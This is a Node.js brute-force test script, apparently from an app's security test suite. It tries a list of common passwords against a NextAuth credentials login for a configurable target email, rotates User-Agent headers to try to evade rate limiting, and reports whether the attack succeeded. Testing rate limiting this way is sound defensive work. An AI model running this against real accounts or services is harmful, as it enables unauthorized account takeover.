/**
 * BRUTE FORCE ATTACK SCRIPT
 * 
 * This script tests the application's resistance to brute force password attacks.
 * It attempts to authenticate with multiple password combinations against a target account.
 * 
 * WARNING: This script is for authorized security testing only!
 * 
 * Attack Scenario:
 * - Tests if rate limiting effectively prevents brute force attacks
 * - Attempts multiple password combinations for a given username/email
 * - Measures response times and error messages to detect rate limiting
 * - Tests IP-based rate limit bypass attempts (User-Agent rotation)
 */

const axios = require('axios');
const https = require('https');

// Configuration
const BASE_URL = process.env.BASE_URL || 'https://localhost:3000';
const TARGET_EMAIL = process.env.TARGET_EMAIL || 'test@example.com';
const DELAY_MS = process.env.DELAY_MS ? parseInt(process.env.DELAY_MS) : 1000; // Delay between requests (ms)
const MAX_ATTEMPTS = process.env.MAX_ATTEMPTS ? parseInt(process.env.MAX_ATTEMPTS) : 10;

// Common passwords to try (for demonstration purposes)
const COMMON_PASSWORDS = [
    'password123',
    '123456',
    '12345678',
    'qwerty',
    'abc123',
    'password1',
    'admin',
    'letmein',
    'welcome',
    'monkey',
    '1234567890',
    'dragon',
    'master',
    'hello',
    'freedom',
    'whatever',
    'qwerty123',
    'trustno1',
    '123123',
];

// User agents for IP/User-Agent rotation (bypass attempt)
const USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15',
];

// Create axios instance that ignores SSL certificate errors (for localhost testing)
const axiosInstance = axios.create({
    httpsAgent: new https.Agent({
        rejectUnauthorized: false // Only for localhost testing!
    }),
    timeout: 10000,
});

/**
 * Attempt to sign in with credentials
 */
async function attemptLogin(email, password, userAgent = null) {
    try {
        const headers = {};
        if (userAgent) {
            headers['User-Agent'] = userAgent;
        }

        // NextAuth v4 credentials endpoint - uses form-urlencoded
        const params = new URLSearchParams();
        params.append('email', email);
        params.append('password', password);
        params.append('redirect', 'false');
        params.append('callbackUrl', BASE_URL);
        params.append('json', 'true');
        params.append('csrfToken', ''); // CSRF token (empty for testing, may need to fetch from page)

        const response = await axiosInstance.post(
            `${BASE_URL}/api/auth/callback/credentials`,
            params.toString(),
            {
                headers: {
                    ...headers,
                    'Content-Type': 'application/x-www-form-urlencoded',
                },
                validateStatus: (status) => status < 500, // Don't throw on 4xx
                maxRedirects: 0, // Don't follow redirects
            }
        );

        return {
            success: response.status === 200,
            status: response.status,
            data: response.data,
            headers: response.headers,
        };
    } catch (error) {
        return {
            success: false,
            error: error.message,
            status: error.response?.status || 0,
            data: error.response?.data || null,
        };
    }
}

/**
 * Sleep function for delays
 */
function sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

/**
 * Main brute force attack function
 */
async function runBruteForceAttack() {
    console.log('='.repeat(70));
    console.log('BRUTE FORCE ATTACK TEST');
    console.log('='.repeat(70));
    console.log(`Target: ${TARGET_EMAIL}`);
    console.log(`Base URL: ${BASE_URL}`);
    console.log(`Max Attempts: ${MAX_ATTEMPTS}`);
    console.log(`Delay: ${DELAY_MS}ms between requests`);
    console.log('='.repeat(70));
    console.log('');

    const results = {
        attempts: [],
        successful: false,
        rateLimited: false,
        totalAttempts: 0,
        startTime: Date.now(),
    };

    // Try common passwords
    for (let i = 0; i < Math.min(MAX_ATTEMPTS, COMMON_PASSWORDS.length); i++) {
        const password = COMMON_PASSWORDS[i];
        const attemptNum = i + 1;

        console.log(`[Attempt ${attemptNum}/${MAX_ATTEMPTS}] Trying password: "${password}"`);

        // Rotate User-Agent to test rate limit bypass
        const userAgent = USER_AGENTS[i % USER_AGENTS.length];
        
        const startTime = Date.now();
        const result = await attemptLogin(TARGET_EMAIL, password, userAgent);
        const responseTime = Date.now() - startTime;

        results.totalAttempts++;
        results.attempts.push({
            attempt: attemptNum,
            password: password,
            success: result.success,
            status: result.status,
            responseTime: responseTime,
            error: result.error,
            rateLimitHeaders: {
                limit: result.headers?.['x-ratelimit-limit'],
                remaining: result.headers?.['x-ratelimit-remaining'],
                reset: result.headers?.['x-ratelimit-reset'],
                retryAfter: result.headers?.['retry-after'],
            },
        });

        // Check if we got rate limited
        if (result.status === 429) {
            console.log(`  ❌ Rate Limited! Status: ${result.status}`);
            console.log(`  Retry After: ${result.headers?.['retry-after'] || 'N/A'} seconds`);
            results.rateLimited = true;
            
            // Wait for rate limit window if we want to continue
            const retryAfter = parseInt(result.headers?.['retry-after'] || '0');
            if (retryAfter > 0) {
                console.log(`  ⏳ Waiting ${retryAfter} seconds for rate limit to reset...`);
                await sleep(retryAfter * 1000);
            }
        } else if (result.success) {
            console.log(`  ✅ SUCCESS! Password "${password}" worked!`);
            console.log(`  Response:`, result.data);
            results.successful = true;
            break;
        } else {
            console.log(`  ❌ Failed. Status: ${result.status}`);
            if (result.data?.error) {
                console.log(`  Error: ${result.data.error}`);
            }
        }

        console.log(`  Response Time: ${responseTime}ms`);
        console.log(`  Rate Limit Remaining: ${result.headers?.['x-ratelimit-remaining'] || 'N/A'}`);
        console.log('');

        // Delay between attempts (except for the last one)
        if (i < Math.min(MAX_ATTEMPTS, COMMON_PASSWORDS.length) - 1 && !results.rateLimited) {
            await sleep(DELAY_MS);
        }
    }

    // Summary
    results.endTime = Date.now();
    results.duration = results.endTime - results.startTime;

    // Determine attack result
    const attackSucceeded = results.successful; // If password was found
    const attackFailed = !results.successful && (results.rateLimited || results.totalAttempts >= 5);

    console.log('');
    console.log('='.repeat(70));
    console.log('ATTACK SUMMARY');
    console.log('='.repeat(70));
    console.log(`Total Attempts: ${results.totalAttempts}`);
    console.log(`Duration: ${(results.duration / 1000).toFixed(2)} seconds`);
    console.log(`Successful Login: ${results.successful ? 'YES - VULNERABILITY FOUND!' : 'NO'}`);
    console.log(`Rate Limited: ${results.rateLimited ? 'YES - Protection worked' : 'NO - Protection may be insufficient'}`);
    console.log('='.repeat(70));

    // ATTACK VERDICT - Clear statement
    console.log('');
    console.log('='.repeat(70));
    console.log('ATTACK VERDICT');
    console.log('='.repeat(70));
    if (attackSucceeded) {
        console.log('🔴 ATTACK SUCCEEDED');
        console.log('');
        console.log('The brute force attack was successful in gaining unauthorized access.');
        console.log('A valid password was found, indicating a CRITICAL security vulnerability.');
        console.log('');
        console.log('This means:');
        console.log('  ❌ Rate limiting did NOT prevent the attack');
        console.log('  ❌ Account lockout did NOT prevent the attack');
        console.log('  ❌ Security protections were insufficient');
    } else {
        console.log('🟢 ATTACK FAILED');
        console.log('');
        if (results.rateLimited) {
            console.log('The brute force attack was blocked by rate limiting.');
            console.log('Security protections successfully prevented unauthorized access.');
            console.log('');
            console.log('This means:');
            console.log('  ✅ Rate limiting is working correctly');
            console.log('  ✅ Account lockout is functioning');
            console.log('  ✅ Security protections are effective');
        } else if (results.totalAttempts >= 5) {
            console.log('The brute force attack failed after multiple attempts.');
            console.log('No valid password was found within the test attempts.');
            console.log('');
            console.log('This means:');
            console.log('  ✅ Password was not compromised');
            console.log('  ⚠️  However, verify that rate limiting triggered');
        } else {
            console.log('The brute force attack failed.');
            console.log('No valid password was found.');
            console.log('');
            console.log('This means:');
            console.log('  ✅ Password was not compromised');
        }
    }
    console.log('='.repeat(70));

    // Security assessment
    console.log('');
    console.log('SECURITY ASSESSMENT:');
    if (results.successful) {
        console.log('  ⚠️  CRITICAL: Brute force attack succeeded!');
        console.log('  → Implement stronger rate limiting');
        console.log('  → Consider account lockout after failed attempts');
        console.log('  → Implement CAPTCHA after multiple failures');
    } else if (results.rateLimited) {
        console.log('  ✅ Rate limiting is working');
        console.log('  → Consider if rate limit window and attempts are sufficient');
    } else {
        console.log('  ⚠️  WARNING: Rate limiting may not be working as expected');
        console.log('  → Verify rate limiting is properly configured');
    }

    // Store verdict in results
    results.attackSucceeded = attackSucceeded;
    results.attackFailed = attackFailed;
    results.verdict = attackSucceeded ? 'SUCCEEDED' : 'FAILED';

    return results;
}

// Run the attack
if (require.main === module) {
    runBruteForceAttack()
        .then((results) => {
            console.log('');
            console.log('Attack completed. Results logged above.');
            console.log('');
            console.log(`Final Verdict: ATTACK ${results.verdict}`);
            process.exit(results.successful ? 1 : 0); // Exit with error if vulnerability found
        })
        .catch((error) => {
            console.error('Error running attack:', error);
            process.exit(1);
        });
}

module.exports = { runBruteForceAttack, attemptLogin };

